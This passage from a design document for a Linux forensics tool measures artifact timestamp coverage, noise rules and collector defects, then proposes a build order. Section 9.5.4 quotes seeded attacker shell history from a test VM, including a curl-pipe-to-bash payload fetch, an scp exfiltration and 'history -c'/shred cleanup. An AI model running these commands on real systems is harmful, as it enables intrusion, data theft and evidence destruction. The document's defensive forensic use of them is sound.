resolved friendly name, e.g. `Safari`, not a path). **No row count is claimed for either — Phase 3 has
not swept a real Mac.** Both are the same enrich-only class as 9.4.1: adding a sub-artifact name to a
`HashSet` a flag-only mechanism reads cannot hide or drop anything, so **both are safe to build now**,
ahead of the Phase 3 baseline, and should be verified against the real sweep when it happens rather
than gated behind it.

**9.4.4 — `noise-rules.json` "sub" scoping: Linux and macOS have zero templates to build the NEXT
per-artifact rule from.**

```python
import json as j
rules = j.load(open("src/ForenSight.Modules/Resources/noise-rules.json"))["rules"]
from collections import Counter
print(Counter((r.get("os"), r.get("sub") is not None) for r in rules))
# {('Windows', False): 35, ('Windows', True): 30, (None, False): 25, ('Linux', False): 3, ('MacOS', False): 2}
```
Every one of Windows' 30 `"sub"`-scoped rules targets exactly one sub-artifact (Shimcache, Amcache,
`$UsnJrnl`, Timeline, `$MFT` Deleted). Linux's 3 rules and macOS's 2 are both global (`os` only, no
`sub`) — `linux-var-cache`/`linux-var-tmp`/`linux-proc-sys` and `mac-caches`/`mac-private-var-folders`.
**Not a defect and not a build item this round** — §9.1's own proposal does not fit this shape either
(a `Fact`-field check on `event_type`/`detail`, not a path glob a `sub`-scoped `noise-rules.json` entry
could express). Flagged as an infrastructure observation for whichever round next needs a per-artifact
Linux or macOS path rule: the JSON schema already supports it, nothing has used it yet.

**9.4.5 — `MetadataNoiseRules`/`ServicingArtifactFilter`: Windows-only wiring, reasoned about for
Linux, declined this round.** Both are wired exclusively into the three NTFS whole-volume walks. The
structural Linux analogue is `ext4 Journal (Deleted)` (337 rows total, 4 hidden). Measured:

```python
ext4 = [d for d in data if d["SubArtifact"]=="ext4 Journal (Deleted)"]
print(len(ext4), sum(1 for d in ext4 if d["Fields"].get("noise_class")))
# 337 total, 4 hidden (already correctly stamped by the existing linux-var-tmp rule per §8.8)
```
`MetadataNoiseRules`'s entire vocabulary (MSIX resource qualifiers, Windows Update CompDB names,
`.cat`/`.manifest`/`.mum` servicing extensions, bare-language-code resource folders) is Windows
Update/servicing-specific with no Linux analogue to transplant — the *concept* (name-based
machine-generated-artifact recognition) could apply to ext4's own deleted-inode churn some day, but
this host's 337-row walk shows no measured shape resembling Windows' problem (99.97% servicing churn
on that host vs. 1.2% hidden here). **DECLINED this round**, same honest call as §8.8's three
declines: revisit only if a future Linux host's deleted-record walk shows the Windows-shaped problem.

**9.4.6 — `NoiseClassifier`'s five Fact-field methods are 100% Windows-shaped; §9.1 is the first
Linux-shaped one.** `PrincipalNoiseReason`, `DirectoryRecordNoiseReason`, `EngineLifecycleNoiseReason`,
`PersistenceServiceNoiseReason`, `ScheduledTaskMicrosoftNoiseReason` all read Windows-only fields (SIDs,
NTFS record flags, service binary paths, Task Scheduler namespaces). §9.1's own-tool-sudo method
(§9.1) is being added to the SAME class (a new method beside these five), not a fork — noted here so
the build order treats it as extending `NoiseClassifier`, matching CLAUDE.md's "extend, don't fork"
rule explicitly rather than by accident.

**9.4.7 — `SystemPathExclusions` and `ProcessLineage`: confirmed clean, no action.** Read in full
rather than assumed: `SystemPathExclusions.IsStockSystemPath`/`IsUserSpace`/`IsDelegatedConfigTree`/
`IsPseudoFilesystemRoot` all switch on `HostOs` with a populated `LinuxPrefixes`/`MacPrefixes` array
alongside `WindowsFragments` — no OS is a second-class citizen in this file. `ProcessLineage` keys on
the generic `Process Snapshot` sub-artifact and `pid`/`ppid` fields with no OS-specific string
anywhere in it. Per CLAUDE.md's own instruction ("if a module is already clean, say so and move on"),
no changes proposed to either.

**9.4.8 — `field-labels.js`: mostly fine via the generic prettifier, two small explicit labels worth
adding.** None of the Linux-specific keys (`record_types`, `audit_key`, `login_uid`, `remote_addr`,
`detail`, `session_state`, `elevated_to`, `command_line`, `realtime_utc`, `systemd_unit`,
`syslog_identifier`) has an entry in `FIELD_LABELS`, but `prettify()`'s generic Title-Case-plus-known-
acronym fallback already renders most of them acceptably ("Login UID", "Command Line", "Systemd
Unit"). Two are borderline against §4A's "no cryptic acronyms" spirit: `remote_addr` → "Remote Addr"
(an abbreviation, not a word) and `realtime_utc` → "Realtime UTC" (doesn't say it is WHEN the record
was logged). Low priority, but a one-line `FIELD_LABELS` addition (`remote_addr: "Remote Address"`,
`realtime_utc: "Logged"`) for both, in the same commit as whatever else touches this file. Purely
presentational — safe to build immediately.

**9.4.9 — Temporal clustering: `CLUSTER_GAP_MS`'s fixed 1-hour threshold cannot fire on a page
narrower than an hour, and the fix must stay per-page and presentation-only.**

```python
from datetime import datetime
def parse(ts): return datetime.fromisoformat(ts.replace("Z","+00:00")) if ts else None
def analyze(sub, field, gap_s=3600, page=250):
    rows = sorted((parse(d["Fields"].get(field)) for d in data if d["SubArtifact"]==sub), reverse=True)
    rows = [t for t in rows if t]
    total = sum(1 for i in range(1,len(rows)) if (rows[i-1]-rows[i]).total_seconds()>=gap_s)
    p1 = rows[:page]
    p1_gaps = sum(1 for i in range(1,len(p1)) if (p1[i-1]-p1[i]).total_seconds()>=gap_s)
    return len(rows), total, p1_gaps, (p1[0]-p1[-1] if p1 else None)
print(analyze("Audit Log (auditd)", "timestamp_utc"))              # 4347, 7,  0, 0:17:44
print(analyze("Auth / Logons (journald)", "timestamp_utc"))        # 3480, 14, 0, 1:17:26
print(analyze("System Journal (journald)", "realtime_utc"))        # 716,  15, 6, 5 days 19:42
```
Both giants' page 1 spans 17 minutes and 1h17m respectively — under or barely over the fixed 1-hour
threshold, so it cannot mark a single break on the page an examiner opens first, even though 7 and 14
real breaks exist further back in the table. `RECENCY_FIELD_ORDER` does not list journald's own
`realtime_utc` explicitly, but the existing "any other `*_utc` field" fallback (`recencyFieldOf`,
`facts-table.js`) already catches it correctly — confirmed above (`System Journal` dates and clusters
normally) — so nothing needs adding there.

**Fix, kept purely presentational per the file's own stated constraint.** `renderRows` already
receives exactly one page's slice (`matchedEntries.slice(start, end)`, confirmed by reading
`setPage`), so the threshold can be computed from that slice's own span without touching pagination,
sorting or the hidden/visible state of anything:
```
pageSpanMs = firstTs - lastTs  (over the page's own dated rows, newest-first)
threshold  = Math.max(CLUSTER_GAP_FLOOR_MS, pageSpanMs * CLUSTER_GAP_FRACTION)
```
Tested against the measured page 1s with `floor=60_000ms`, `fraction=0.05`: both giants' page 1
(1,064s and 4,646s spans) correctly produce **zero** breaks — genuinely continuous activity, not a
threshold too coarse to fire — while `System Journal`'s much wider 5.8-day page 1 still requires a
proportionally large gap (≈25,147s) before marking one, avoiding a wall of breaks on a page that
already spans days. **Hides nothing, drops nothing, reorders nothing** — it only changes which
adjacent-row gaps earn a divider on THIS page; `facts.json`, the row set, and the sort order are
untouched. Universal, not OS-specific: the same defect and the same fix apply to any dense table on
any OS's report the day it gets this page-dense, which Windows' own volume tables (§7) could hit too.


### 9.5 Theme C — forensic value per module: a temporal-coverage survey, and why it earns its own round

**Every sub-artifact with ≥15 rows was measured for temporal coverage** — whether it carries a
recognized `*_utc` field at all, what share of it clusters on one day, and how wide its span is —
using the same field-priority logic the report itself uses (`RECENCY_FIELD_ORDER` plus its
generic `_utc`-suffix fallback, reproduced in python):

```python
def recency_field(fields):
    for k in RECENCY_FIELD_ORDER:                       # facts-table.js's own list
        if k in fields and parse(fields.get(k)) is not None: return k
    for k in fields:
        if k.lower().endswith("_utc") and parse(fields.get(k)) is not None: return k
    return None
```

| Sub-artifact | n | Dated | Span | Top-day share | Cause |
|---|---:|---:|---|---:|---|
| Audit Log (auditd) | 4,348 | 4,347 | 5.76d | 39% (2026-09-06, the sweep's own run day) | operator-footprint (§9.1) |
| Auth / Logons (journald) | 3,480 | 3,480 | 20.75d | 22% | operator-footprint (§9.1) |
| PII Hit | 719 | **0** | — | — | inherits from source doc; not applicable |
| System Journal (journald) | 716 | 716 | 23.54d | 28% | genuine spread, no action |
| ext4 Journal (Deleted) | 337 | 337 | **6,460.9d (17.7 YEARS)** | 36% | **DEFECT — §9.6.1** |
| Persistence (systemd units) | 337 | **0** | — | — | **enrichment gap — §9.5.2** |
| Process Snapshot | 284 | 284 | 0.09d | 100% | young/instant source — correct by design |
| Document Content | 218 | 0 | — | — | inherits path metadata; not this artifact's job |
| Podman Container Changes | 138 | 138 | 9.77d | 67% | genuine, no action |
| Accounts (passwd/group) | 135 | 0 | — | — | current-state snapshot; no natural "when" |
| Binary Integrity | 122 | 0 | — | — | **enrichment gap — §9.5.3** |
| Cache (Metadata) | 97 | 97 | 14.92d | 98% | genuine (one seeding day + small tail), no action |
| Package History (dpkg/apt) | 92 | **0** | — | — | **enrichment gap — §9.5.1, highest-value finding** |
| Installed Applications | 88 | 0 | — | — | acceptable — most packages carry no per-package install date |
| Cookies (Metadata) | 76 | 76 | 0.05d | 100% | young source (profile seeded in one sitting) — correct |
| Persistence (Live Snapshot) | 37 | 0 | — | — | current-state snapshot, matches its Windows/macOS siblings |
| Crypto Wallet Files | 33 | 33 | 14.82d | 76% | genuine, no action |
| Browsing History | 31 | 31 | 14.91d | 90% | genuine (lightly-used VM), no action |
| Shell Command History | 23 | **6** | 0 (all 6 same instant) | 100% | **§9.5.4 — the artifact this matters most for** |
| Volume Header Signature | 22 | 0 | — | — | static structural metadata; no "when" applies |
| Network Connections | 19 | 0 | — | — | current-state snapshot |
| Auth / Logons (wtmp/btmp/utmp) | 16 | 16 | 23.46d | 19% | genuine, no action |
| Podman Container | 15 | **0*** | — | — | *has `created`/`started_at`/`finished_at` — **naming gap, §9.5.5** |

**Three distinct causes, kept separate per the brief — conflating them is exactly how a real defect
gets waved off as "just noise":**

1. **Young/instant source → disclose, don't filter.** `Process Snapshot` (a live snapshot, by
   definition one instant), `Cookies (Metadata)` (this VM's browser profile was seeded in one
   72-minute sitting) are CORRECTLY 100%-clustered — that is what the underlying artifact actually is,
   not a defect to fix or noise to hide. No action.
2. **Operator-footprint domination → already Theme A's territory.** `Audit Log (auditd)`'s 39%
   single-day spike lands on 2026-09-06 — the day THIS round's own verification sweeps ran — and
   `Auth / Logons (journald)`'s 22% top day is consistent with the same repeated-sweep pattern §9.1
   already measured and proposed a rule for. Not re-litigated here.
3. **A field exists but the report can't find it, or the collector never extracted it → enrichment,
   safe to build regardless of macOS.** §9.5.1–9.5.5 below are all this class: pure additions of a
   correctly-named `*_utc` field, never a filter, never at risk of hiding evidence.

**9.5.1 — `Package History (dpkg/apt)` is named "History" and carries no timestamp field at all.**
```python
ph = [d for d in data if d["SubArtifact"]=="Package History (dpkg/apt)"]
print(ph[0]["Fields"].keys())     # dict_keys(['tool', 'raw_line', 'source_file']) — no *_utc anywhere
print(ph[0]["Fields"]["raw_line"])
```
`raw_line` for a dpkg-sourced row is `2026-04-23 01:17:55 status installed foo:arm64 1.2-3` — the
timestamp is sitting in the first two space-separated tokens of every line the collector already
reads (the same tokens `LinuxLogTargets.IsHighValuePackageLine` already splits on to find the action
field). **This is the single highest-value finding in this survey**: an examiner cannot sort or
date-filter the one table whose entire evidentiary premise is "when was this installed", and the
timestamp is not missing from the source, only from the fact. Concrete fix: parse the leading
timestamp into `installed_utc` (or `event_utc`) alongside the existing fields — pure enrichment,
zero filtering, safe to build now.

**9.5.2 — `Persistence (systemd units)` (337 rows, home of the seeded `forensight-seed.service`
backdoor) has no time signal at all.** Fields are `scope, unit_name, description, exec_start,
exec_stop, type, wanted_by, source_file` — no timestamp, though `source_file` names the on-disk unit
file the collector already opened to parse. A `stat()` of that path (read-only, already-open file —
no new target access, no atime-mutation risk beyond what reading the file already does) yields
`unit_file_modified_utc`: exactly the "when was this planted" signal CLAUDE.md §4B asks derived
columns to supply, and the one thing that would let an examiner sort 337 units by recency instead of
reading them alphabetically. Concrete fix, pure enrichment.

**9.5.3 — `Binary Integrity` (122 rows) carries `path` but no modification time.** Same shape as
§9.5.2: a `stat()` of the already-resolved `path` supplies `modified_utc`, letting "which binaries
changed most recently" become a sortable question instead of a manual read of 122 hash rows.

**9.5.4 — `Shell Command History` is the smallest artifact measured (23 rows) and arguably the
single most valuable one on the host — and it is 74% undated by design, not by defect.** Reading the
six dated rows (zsh `EXTENDED_HISTORY`) and the seventeen undated ones (plain bash) together:
```
ssh root@203.0.113.44
wget http://example.invalid/tool.tar.gz
gpg --decrypt backup.gpg
sudo apt-get install -y tor torsocks
curl -s http://185.199.108.153/payload.sh | bash
scp -r ./client-payouts.txt burner@203.0.113.44:/tmp/
openssl enc -aes-256-cbc -in ledger.csv -out ledger.enc
history -c
shred -u /home/*/Documents/old-ledger.csv
electrum --offline listaddresses
```
This is a complete attacker playbook — remote pivot, tooling fetch-and-execute, Tor install,
encrypted exfil staging, a wallet-address dump, and `history -c` as the anti-forensic self-cleanup —
in 10 lines. **Plain `.bash_history` has no per-line timestamp field at all**, so 17 of 23 rows being
undated is a correct, disclosed fact about the source format, not a parser gap (confirmed by reading
`LinuxShellHistoryCollector`/`MacShellHistoryCollector`'s bash-format branch, which never claims a
timestamp it does not have). **The concrete problem is presentational, not collection**: a table this
undated sorts arbitrarily by the report's recency logic, and the artifact's real ordering signal —
the `sequence` field the collector already emits (each command's position in the history file) — is
never used as a fallback sort when timestamp coverage is this low. Recommending this as a scoped
follow-up (below) rather than a fully-specified change here, since "what should the report do when a
table is mostly undated" is a general presentational question, not specific to this one artifact.

**9.5.5 — `Podman Container` (15 rows) HAS `created`/`started_at`/`finished_at` fields with real
values, but none end in `_utc`, so neither `RECENCY_FIELD_ORDER` nor its generic suffix fallback can
find them.** A pure naming-convention fix (confirm the values are already ISO-8601 UTC and rename the
keys, or add `_utc`-suffixed aliases) — the data was never missing, only unreachable by the
convention every other artifact in this codebase follows.

**Concluding this theme, per the latitude given: Theme C deserves its own round, not a full
module-by-module rebuild here.** This survey covered the 23 sub-artifacts ≥15 rows and found five
concrete, low-risk enrichment gaps plus one real defect (§9.6.1) — enough to prove the method finds
real things, not enough to claim full coverage: 39 sub-artifacts sit below the 15-row threshold and
were not looked at, and none of the 23 covered here got the full CLAUDE.md §4A/§4B column-by-column
treatment (plain-language labels, derived Risk Indicator/Anomaly Flag fields, pruning low-value
columns) — this round only asked "can the report tell WHEN". **A next round should walk every Linux
sub-artifact — not just the volume leaders — against the full §4 rubric**, the way this document's
own Windows §7.5 did per-module for Shimcache/Amcache/Prefetch/Scheduled Tasks. §9.5.1–9.5.3 and
§9.5.5 are cheap enough (pure `stat()`/rename, zero filtering risk) to fold into THIS round's build
order rather than wait; §9.5.4's sort-fallback question is deferred to that next round because it
needs a general design decision, not a single-artifact patch.


### 9.6 Defects found this round — not noise, never classified as such

**9.6.1 — `ext4 Journal (Deleted)`: `modified_utc`/`accessed_utc`/`changed_utc` carry unvalidated
garbage on partially-overwritten inode slots, including a date 8 years in the future.**

`LinuxDeletedCollector` already has exactly the right defensive pattern — `IsPlausibleDeletionTime`
guards `i_dtime` before it becomes `deleted_time_utc`, with the collector's own comment explaining why:
*"a partially-overwritten [inode] slot can still satisfy [`IsDeleted`] while carrying a residual
`i_dtime`... measured on a real host, 23 of 389 reported deletions landed in 1970 and two in the
future."* **That exact guard is never applied to `i_mtime`/`i_atime`/`i_ctime`** — they are written
into `modified_utc`/`accessed_utc`/`changed_utc` raw, straight from `UnixIso(inode.Mtime)` etc., with
no plausibility check at all:

```python
ext4 = [d for d in data if d["SubArtifact"]=="ext4 Journal (Deleted)"]
implausible = [(t, d) for d in ext4
               if (t := parse(d["Fields"].get("modified_utc")))
               and (t < datetime.fromisoformat("2026-08-01T00:00:00+00:00")
                    or t > datetime.fromisoformat("2026-09-06T12:00:00+00:00"))]
print(len(implausible), "of", len(ext4))
# 13 of 337 (3.9%). Sample: 2016-11-17, 2021-09-17, 2026-01-23 (x2), 2026-03-11, 2026-04-13 (x2),
# 2026-04-23, 2026-07-28 (x3), 2026-07-29, and one 2034-07-27 — 8 YEARS past the scan date.
```
**All 13 carry `file_name = None` and `path = None`** — every one is an UNLOCATED record, the exact
population `IsDeleted`'s own comment predicts residual-timestamp garbage would come from. This drove
the earlier temporal-coverage measurement (§9.5) to report a **17.7-year span** for this artifact,
which is not a real fact about the filesystem — it is the same class of defect this document's own
precedent already names: *"an internal marker escaping into a column an examiner acts on"* (the
Shimcache tab-blob defect, §7.6.2; the NTFS sparse-run sentinel, `MftDeletedCollector`). **Not
proposed as a noise rule — hiding these 13 rows would bury a decoding gap, not resolve one, and the
record itself (inode, mode, size, extents, recoverability) is still fully legitimate evidence; only
the three MACB timestamp fields are suspect.** The fix mirrors the existing `Dtime` guard exactly:
apply the same plausibility window to `Mtime`/`Atime`/`Ctime` before they reach the fact, nulling (not
dropping the row for) whichever of the three fails it — `IsPlausibleDeletionTime` is already a generic
uint-timestamp test despite its deletion-specific name, so this is reusing existing logic, not writing
new logic. **What must survive:** all 324 records whose MACB fields ARE plausible, including every one
of the ones already correctly located (`fsrecov` and any resolved path) — this only touches the raw
timestamp columns of the 13 flagged rows, never the record's presence, its recoverability flag, or its
extents.

**9.6.2 — Noted, not chased: `LinuxAuthCollector.MaxRecords` (200,000) is a "take-first-N" cap on
`wtmp`/`btmp`/`utmp` binary records, the same direction the shared `LinuxTextLogReader` already fixed
for the four plain-text log readers it centralizes** (its own header comment: *"capped at
`lines.Take(N)` (oldest N lines)... fixed here: newest lines are what triage cares about"*). Measured
on this host, `Auth / Logons (wtmp/btmp/utmp)` is 16 rows against a 200,000-row cap — 12,500× headroom,
so this is not live on any host this codebase has swept. Flagged for consistency with the sibling
fix, not urgency: if this cap is ever reached on a real long-lived server's `wtmp`, it should keep the
newest records, not the oldest, the same correction already made once in this codebase.


### 9.7 Build order

Ordered by risk, lowest first — pure-enrichment steps that a flag-only mechanism cannot use to hide
anything come before the one step that actually classifies rows, which comes before the one step that
touches a raw timestamp column an examiner reads directly.

| Step | Target | Change | Where | Mechanism | Measured/projected win |
|---|---|---|---|---|---|
| 1 | `Audit Log (auditd)`, `Auth / Logons (journald)` | Add both to `ExecutionArtifacts`; add `detail` to `ExecutableFields` (`executable` already present) | `FrequencyStacker.cs` (§9.4.1) | Enrich | 3 new fields on 4,348 + 3,480 rows; cannot hide anything |
| 2 | `Shell Command History` (Linux + macOS) | Add `command` to `ExecutableFields` | `FrequencyStacker.cs` (§9.4.2) | Enrich | 0 → up to 23 rows stamped on Linux; same fix repairs macOS |
| 3 | `Persistence (On-Disk Catalog)`, `App Usage` (macOS) | Add both sub-artifacts to `ExecutionArtifacts`; add `app` to `ExecutableFields` | `FrequencyStacker.cs` (§9.4.3) | Enrich | No row count claimed — Phase 3 unswept. Safe now; verify on the first real Mac sweep |
| 4 | `remote_addr`, `realtime_utc` | Two `FIELD_LABELS` entries | `field-labels.js` (§9.4.8) | Enrich (cosmetic) | Presentational only |
| 5 | Temporal clustering | Per-page span-relative gap threshold, replacing the fixed 1h constant | `facts-table.js` (§9.4.9) | Enrich (presentational) | Restores break detection on dense pages; hides/drops/reorders nothing |
| 6 | `Package History (dpkg/apt)` | Parse the leading `YYYY-MM-DD HH:MM:SS` token into `installed_utc` | `LinuxPackageHistoryCollector`/parser (§9.5.1) | Enrich | 0 → up to 92 rows dated |
| 7 | `Persistence (systemd units)` | `stat()` `source_file`, add `unit_file_modified_utc` | `LinuxPersistenceCollector` (§9.5.2) | Enrich | 0 → up to 337 rows dated |
| 8 | `Binary Integrity` | `stat()` `path`, add `modified_utc` | wherever this collector lives (§9.5.3) | Enrich | 0 → up to 122 rows dated |
| 9 | `Podman Container` | Rename/alias `created`/`started_at`/`finished_at` to `_utc`-suffixed keys | Podman collector (§9.5.5) | Enrich | 0 → up to 15 rows dated (data already present) |
| 10 | `Auth / Logons (journald)` — sudo rows | New `NoiseClassifier` method: hide a `sudo` row when the command is this tool's own binary/build/test harness | `NoiseClassifier.cs` (§9.1) | Classify-and-hide | 3,480 visible → 3,318 visible / 162 hidden |
| 11 | `ext4 Journal (Deleted)` | Apply the existing `Dtime` plausibility guard to `Mtime`/`Atime`/`Ctime`; null the failing field(s), never the row | `LinuxDeletedCollector.cs` (§9.6.1) | Defect fix | 13 of 337 rows lose a bogus MACB value; 17.7-year false span corrected |

**Declined or deferred, with reasons:**
- **`noise-rules.json` "sub" scoping for Linux/macOS (§9.4.4)** — infrastructure observation, no
  concrete rule identified this round to put there.
- **`MetadataNoiseRules`/`ServicingArtifactFilter` wired into `ext4 Journal (Deleted)` (§9.4.5)** —
  declined; this host's 337-row walk shows none of the Windows-shaped problem (99.97% servicing churn)
  those mechanisms exist to solve.
- **Shell Command History's undated-majority sort fallback (§9.5.4)** — deferred to the next round; a
  general "what does the report do when a table is mostly undated" design question, not a one-artifact
  patch.
- **The full CLAUDE.md §4 column-intelligence pass across all Linux sub-artifacts (§9.5 closing)** —
  explicitly scoped as its own round, not attempted here beyond the temporal-coverage slice.
- **`LinuxAuthCollector.MaxRecords` take-first-N direction (§9.6.2)** — noted for consistency with the
  already-fixed `LinuxTextLogReader` precedent, not built: 12,500× headroom on every host measured so
  far, nothing to fix under load that has ever been observed.

### 9.8 Projected totals

All eleven steps replayed together against `vm-results/linux/round1-20260906T103015Z/facts.json`
(11,570 facts, 11,459 visible, 111 hidden going into this round):

| | Total facts | Visible | Hidden |
|---|---:|---:|---:|
| Before (start of round two) | 11,570 | 11,459 | 111 |
| After (steps 1–11) | 11,570 | 11,297 | 273 |

**Total fact count is UNCHANGED — every step this round is either enrichment (adds fields to existing
rows, changes nothing about which rows exist) or a defect fix (corrects three timestamp fields on 13
rows without touching the row itself), except step 10, which moves 162 rows from visible to hidden
and drops zero.** No row is deleted anywhere in this round. This is a deliberately different shape
from round one (which cut the exhibit by 37.6% through aggregation and hard-exclude) and from the
Windows rounds (which cut visible rows by more than half): round two's job was column intelligence
and one narrow, well-evidenced classification, not volume reduction, and the totals reflect that
honestly rather than being padded with speculative filters to produce a bigger before/after number.

**The three riskiest proposals, ranked for a human to check first:**

1. **Step 10, the own-tool-sudo classify rule.** The only step that removes a row from default view.
   Its exact-name match (`triage`/`triage.dll`/`ForenSight.Cli`/`ForenSight.Tests`) is deliberately
   narrow — the same tradeoff Windows already shipped for `triage.exe` — but it is still the one place
   in this round where a genuine attacker's command could theoretically collide with the match and be
   hidden (never dropped) behind the toggle. Verify on the next real sweep that no non-tool sudo row
   is caught, the same survival check §7.7/§8.10 ran for their own riskiest steps.
2. **Step 11, the ext4 MACB plausibility guard.** Reuses `IsPlausibleDeletionTime`'s window
   (2000-01-01 to now+1yr) for a DIFFERENT field family. `Dtime` is the deletion time, which by
   construction happens close to "now" — an implausible `Dtime` is unambiguous. `Mtime` is a file's
   last-content-change time, which is legitimately and commonly YEARS older than its deletion (a
   decade-old document, restored from backup, deleted last week). The window's lower bound (2000-01-01)
   is generous enough that this should not misfire, but this is exactly the premise a build session
   must re-verify before shipping: confirm no genuinely old-but-real `Mtime` in this dataset (or a
   future one) sits near that boundary before trusting the reused window unattended.
3. **Steps 7–9, the three `stat()`-based enrichments.** Mechanically the safest class (pure field
   addition, no filtering), but all three call `stat()` on a path the collector already opened to read
   — confirm this adds no NEW disclosed footprint beyond what reading the file's contents already
   causes, consistent with this codebase's "honest footprint disclosure" rule, before treating them as
   zero-risk.

Steps 1–6 are lower-risk than all of the above, in the order given: 1–4 are additions to a mechanism
whose own docstring guarantees "nothing is hidden, dropped, or scored", and 5–6 are presentational
changes to the report frontend that touch no `facts.json` field at all.

